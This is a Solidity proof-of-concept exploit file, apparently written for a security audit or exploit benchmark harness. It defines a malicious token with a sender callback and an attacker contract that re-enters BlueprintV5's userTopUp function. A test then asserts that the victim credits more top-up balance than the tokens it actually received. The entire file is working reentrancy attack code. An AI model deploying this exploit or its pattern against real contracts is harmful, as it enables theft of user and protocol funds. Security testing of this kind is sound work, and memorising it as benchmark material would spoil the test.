// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IReenterCallback_9010_L06_r1 {
    function onTokenTransfer(uint256 amount) external;
}

contract ReentrantToken_9010_L06_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    bool public inCallback;
    uint256 public transferCount;

    function mint(address to, uint256 amt) external {
        balanceOf[to] += amt;
    }

    function approve(address spender, uint256 amt) external returns (bool) {
        allowance[msg.sender][spender] = amt;
        return true;
    }

    function transfer(address to, uint256 amt) external returns (bool) {
        require(balanceOf[msg.sender] >= amt, "bal");
        balanceOf[msg.sender] -= amt;
        balanceOf[to] += amt;
        return true;
    }

    function transferFrom(address from, address to, uint256 amt) external returns (bool) {
        require(balanceOf[from] >= amt, "bal");
        require(allowance[from][msg.sender] >= amt, "allow");
        balanceOf[from] -= amt;
        balanceOf[to] += amt;
        allowance[from][msg.sender] -= amt;
        transferCount++;
        if (!inCallback && from.code.length > 0) {
            inCallback = true;
            IReenterCallback_9010_L06_r1(from).onTokenTransfer(amt);
            inCallback = false;
        }
        return true;
    }
}

contract ReentrantAttacker_9010_L06_r1 is IReenterCallback_9010_L06_r1 {
    BlueprintV5 public bp;
    ReentrantToken_9010_L06_r1 public token;
    bool public reentered;

    constructor(BlueprintV5 _bp, ReentrantToken_9010_L06_r1 _token) {
        bp = _bp;
        token = _token;
    }

    function attack() external {
        token.approve(address(bp), type(uint256).max);
        bp.userTopUp(address(token), 1);
    }

    function onTokenTransfer(uint256) external override {
        if (!reentered) {
            reentered = true;
            bp.userTopUp(address(token), 1);
        }
    }
}

contract Exploit_9010_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        ReentrantToken_9010_L06_r1 token = new ReentrantToken_9010_L06_r1();
        blueprint.addPaymentAddress(address(token));

        ReentrantAttacker_9010_L06_r1 attacker = new ReentrantAttacker_9010_L06_r1(blueprint, token);
        token.mint(address(attacker), 100);

        _attacker(address(attacker));
        _protocol(blueprint.feeCollectionWalletAddress());
        _measureToken(address(token));

        attacker.attack();

        uint256 credited = blueprint.userTopUpMp(address(attacker), address(token));
        uint256 received = token.balanceOf(blueprint.feeCollectionWalletAddress());

        // Harmful outcome: reentrancy double-credits userTopUpMp beyond tokens actually transferred.
        assertGt(credited, received, "no double credit from reentrancy");
    }
}
